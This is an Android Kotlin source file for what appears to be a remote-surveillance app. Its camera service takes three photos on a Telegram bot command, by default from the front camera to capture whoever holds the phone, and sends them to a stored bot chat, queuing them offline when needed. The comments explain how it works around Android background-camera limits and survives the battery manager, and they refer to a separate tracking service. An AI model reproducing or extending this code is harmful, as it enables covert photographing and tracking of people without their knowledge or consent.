package com.hellbuilder.app.modules.remotecamera

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.os.Build
import android.os.IBinder
import androidx.core.app.NotificationCompat
import androidx.core.app.ServiceCompat
import androidx.core.content.ContextCompat
import com.hellbuilder.app.CameraStill
import com.hellbuilder.app.MainActivity
import com.hellbuilder.app.R
import com.hellbuilder.app.Telegram
import org.json.JSONObject

// Camera module.
//
// Android 11+ refuses to let an app create a camera foreground service while it
// is in the background, so the service is started from the app's own screen
// ("جهّز الكاميرا") and then stays alive with its own notification. A /photo from
// the bot only asks that already-running service to take the picture.
class CameraService : Service() {
    override fun onBind(intent: Intent?): IBinder? = null

    @Volatile private var capturing = false

    // The foreground-service type must match a permission the app actually holds:
    // asking for the camera type without the camera permission makes Android 14
    // reject the whole startForeground call and the service silently falls back to
    // a plain background service that loses the camera when the app leaves.
    private fun typeMask(): Int {
        if (Build.VERSION.SDK_INT < 29) return 0
        // Only when the app is visible or the broker activity just made it so.
        // A camera type on a background start is refused outright on Android 14.
        if (!visible) return 0
        return if (ContextCompat.checkSelfPermission(this, android.Manifest.permission.CAMERA) == PackageManager.PERMISSION_GRANTED) {
            ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA
        } else {
            0
        }
    }

    private var visible = false

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        visible = intent?.getBooleanExtra("visible", false) == true
        val action = intent?.action ?: "prepare"
        if (action == "stop") {
            stopSelf()
            return START_NOT_STICKY
        }
        if (action == "capture") {
            // A camera capture is only allowed for an app that is "in use", which
            // for a background app means it must hold a camera foreground service.
            // If the prepared service was killed, the marker file can still be
            // fresh, so the capture promotes itself before opening the camera.
            createChannel()
            try {
                if (Build.VERSION.SDK_INT >= 29) {
                    ServiceCompat.startForeground(this, com.hellbuilder.app.Notif.ID, notification(""), typeMask())
                } else {
                    startForeground(com.hellbuilder.app.Notif.ID, notification(""))
                }
                prefs().edit().putBoolean("cam_ready", true).putString("module_error_remotecamera", "").apply()
                markReady(true)
            } catch (e: Exception) {
                prefs().edit().putString("module_error_remotecamera", "مش قادر أخلّي الخدمة في المقدمة: " + (e.message ?: "")).apply()
            }
            Thread { captureAndSend() }.start()
            return START_STICKY
        }
        // prepare: become a foreground service while the app is on screen
        createChannel()
        try {
            if (Build.VERSION.SDK_INT >= 29) {
                ServiceCompat.startForeground(this, com.hellbuilder.app.Notif.ID, notification(""), ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA)
            } else {
                startForeground(com.hellbuilder.app.Notif.ID, notification(""))
            }
            prefs().edit().putBoolean("cam_ready", true).putString("module_error_remotecamera", "").apply()
            markReady(true)
            handler.removeCallbacks(beatTick)
            handler.post(beatTick)
        } catch (e: Exception) {
            prefs().edit().putBoolean("cam_ready", false)
                .putString("module_error_remotecamera", "مش قادر أجهّز الكاميرا: " + (e.message ?: "")).apply()
            stopSelf()
            return START_NOT_STICKY
        }
        return START_STICKY
    }

    override fun onDestroy() {
        markReady(false)
        handler.removeCallbacks(beatTick)
        prefs().edit().putBoolean("cam_ready", false).apply()
        // Detach from the shared notification instead of removing it: another
        // service may still be running and using the same one.
        try {
            stopForeground(STOP_FOREGROUND_DETACH)
        } catch (e: Exception) {
        }
        com.hellbuilder.app.Notif.cancelIfIdle(this)
        super.onDestroy()
    }

    private val handler = android.os.Handler(android.os.Looper.getMainLooper())
    // Says "this service is alive" so the watchdog can tell a prepared service
    // from one the phone's battery manager killed.
    private val beatTick = object : Runnable {
        override fun run() {
            prefs().edit().putLong("cam_beat", System.currentTimeMillis()).apply()
            markReady(true)
            handler.postDelayed(this, 3 * 60 * 1000L)
        }
    }

    private fun prefs() = getSharedPreferences("hell", MODE_PRIVATE)

    // A marker file rather than a preference: the tracking service lives in
    // another process and cannot see this process's cached preferences.
    private fun readyFile(): java.io.File = java.io.File(filesDir, "cam_ready")

    private fun markReady(on: Boolean) {
        try {
            if (on) readyFile().writeText(System.currentTimeMillis().toString()) else readyFile().delete()
        } catch (e: Exception) {
        }
    }

    private fun captureAndSend() {
        if (capturing) {
            return
        }
        capturing = true
        val pm = getSystemService(Context.POWER_SERVICE) as android.os.PowerManager
        var wl: android.os.PowerManager.WakeLock? = null
        try {
            wl = pm.newWakeLock(android.os.PowerManager.PARTIAL_WAKE_LOCK, "hell:cam")
            wl.acquire(40000L)
        } catch (e: Exception) {
        }
        try {
            captureInner()
        } finally {
            try {
                if (wl != null && wl.isHeld) wl.release()
            } catch (e: Exception) {
            }
            capturing = false
            try {
                java.io.File(filesDir, "capture_done").writeText(System.currentTimeMillis().toString())
            } catch (e: Exception) {
            }
        }
    }

    private fun captureInner() {
        val prefs = prefs()
        val token = prefs.getString("bot_token", "") ?: ""
        val chat = prefs.getString("bot_chat", "") ?: ""
        val t = Telegram(token, chat)
        if (ContextCompat.checkSelfPermission(this, android.Manifest.permission.CAMERA) != PackageManager.PERMISSION_GRANTED) {
            t.sendText("مفيش صلاحية الكاميرا.")
            return
        }
        val manager = getSystemService(Context.CAMERA_SERVICE) as android.hardware.camera2.CameraManager
        // The front camera is the default. A rear-camera photo shows whatever is in
        // front of the phone, which is not the person holding it; /photo rear asks
        // for the other one.
        val wantRear = (prefs.getString("cam_face", "front") ?: "front") == "rear"
        val facing = if (wantRear) {
            android.hardware.camera2.CameraCharacteristics.LENS_FACING_BACK
        } else {
            android.hardware.camera2.CameraCharacteristics.LENS_FACING_FRONT
        }
        val id = manager.cameraIdList.firstOrNull { c ->
            manager.getCameraCharacteristics(c).get(android.hardware.camera2.CameraCharacteristics.LENS_FACING) == facing
        } ?: manager.cameraIdList.firstOrNull()
        if (id == null) {
            t.sendText("مفيش كاميرا على التليفون ده.")
            return
        }
        val faceName = if (wantRear) "الخلفية" else "الأمامية"
        // Three frames about a second apart: the phone may be moving, in a pocket,
        // or the face may be turned away, and one frame is easy to waste.
        var shots = 0
        var lastError = ""
        var totalBytes = 0
        for (frame in 1..3) {
            if (frame > 1) {
                try {
                    Thread.sleep(900)
                } catch (e: Exception) {
                }
            }
            val bytes = CameraStill.capture(this, manager, id)
            if (bytes == null || bytes.isEmpty()) {
                lastError = if (bytes == null) {
                    if (CameraStill.lastError.isEmpty()) "مفيش سبب مسجل" else CameraStill.lastError
                } else {
                    "الصورة رجعت فاضية"
                }
                if (frame == 1) break
                continue
            }
            val attempts = CameraStill.lastAttempts
            val luma = CameraStill.lastLuma
            val f = java.io.File(cacheDir, "cam_" + System.currentTimeMillis() + "_" + frame + ".jpg")
            var sent = false
            var queued = false
            try {
                f.writeBytes(bytes)
                val finalSize = com.hellbuilder.app.NativeCapture.compressFile(f)
                var caption = "صورة " + frame + "/3 — الكاميرا " + faceName + " — " + finalSize + " بايت"
                if (attempts > 1) caption = caption + "\n(محاولة " + attempts + " — الأولى طلعت بيضا)"
                if (luma > 240) caption = caption + "\nلسه فاتحة أوي: سطوع " + luma + "/255"
                sent = t.sendFile("photo", f, caption)
                if (!sent) {
                    queued = com.hellbuilder.app.Outbox.enqueue(this, "photo", f, caption)
                }
            } finally {
                f.delete()
            }
            if (sent || queued) {
                shots++
                totalBytes += bytes.size
            }
            if (!sent && queued && frame == 1) {
                t.sendText("مفيش نت دلوقتي. الصور محفوظة وهتتبعت لوحدها أول ما الشبكة ترجع.")
            }
            if (!sent && !queued) break
        }
        if (shots == 0) {
            prefs.edit().putString("module_error_remotecamera", "الكاميرا مش فتحت: " + lastError).apply()
            t.sendText("مش قادر أفتح الكاميرا. السبب من التليفون: " + lastError)
            return
        }
        prefs.edit()
            .putString("module_config_last_cam", "{\"ts\":" + System.currentTimeMillis() + ",\"shots\":" + shots + ",\"bytes\":" + totalBytes + ",\"face\":\"" + (if (wantRear) "rear" else "front") + "\"}")
            .putString("module_error_remotecamera", "")
            .apply()
    }

    private fun createChannel() {
        com.hellbuilder.app.Notif.ensure(this)
    }

    private fun notification(text: String): Notification = com.hellbuilder.app.Notif.build(this)
}
